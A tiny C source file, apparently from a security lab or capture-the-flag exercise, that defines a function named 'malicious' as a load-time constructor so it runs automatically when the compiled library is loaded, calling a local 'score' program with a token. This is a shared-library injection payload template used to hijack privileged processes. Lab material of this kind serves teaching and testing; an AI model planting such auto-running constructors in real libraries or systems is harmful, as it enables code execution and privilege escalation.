#include <stdio.h>
#include <stdlib.h>

static void malicious() __attribute__((constructor));

void malicious(){
	system("/usr/local/bin/score b2a226a0-a176-4446-a1ea-85f9764af02a");
}
